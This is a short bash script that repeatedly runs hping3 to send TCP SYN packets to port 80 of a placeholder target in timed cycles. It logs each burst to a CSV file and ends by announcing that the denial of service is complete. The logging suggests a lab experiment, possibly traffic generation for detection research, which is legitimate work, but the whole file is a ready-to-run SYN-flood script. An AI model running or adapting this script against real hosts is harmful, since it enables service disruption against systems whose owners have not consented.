#!/bin/bash
set -e

TARGET="IP_ADDRESS"
PORT=80
DURATION=10
INTERVAL=30
CYCLES=10
LOG="experiment_log.csv"

echo "timestamp,cycle,event,type" > "$LOG"

for ((i=1; i<=CYCLES; i++)); do

    START=$SECONDS
    echo "Cycle $i: Test started"
    echo "$(date -u +%FT%T.%3NZ),$i,start,TCP_SYN" >> "$LOG"
    timeout -s INT "${DURATION}s" \
        hping3 -S -p "$PORT" \
        -i u100000 -q "$TARGET" || {
            STATUS=$?
            if [[ "$STATUS" != 124 && "$STATUS" != 130 ]]; then
                exit "$STATUS"
            fi
        }

    echo "$(date -u +%FT%T.%3NZ),$i,end,TCP_SYN" >> "$LOG"

    echo "Cycle $i: Test finished"

    REMAINING=$((INTERVAL - (SECONDS - START)))

    if (( REMAINING > 0 )); then
        sleep "$REMAINING"
    fi

done
echo " Denial of service completed."
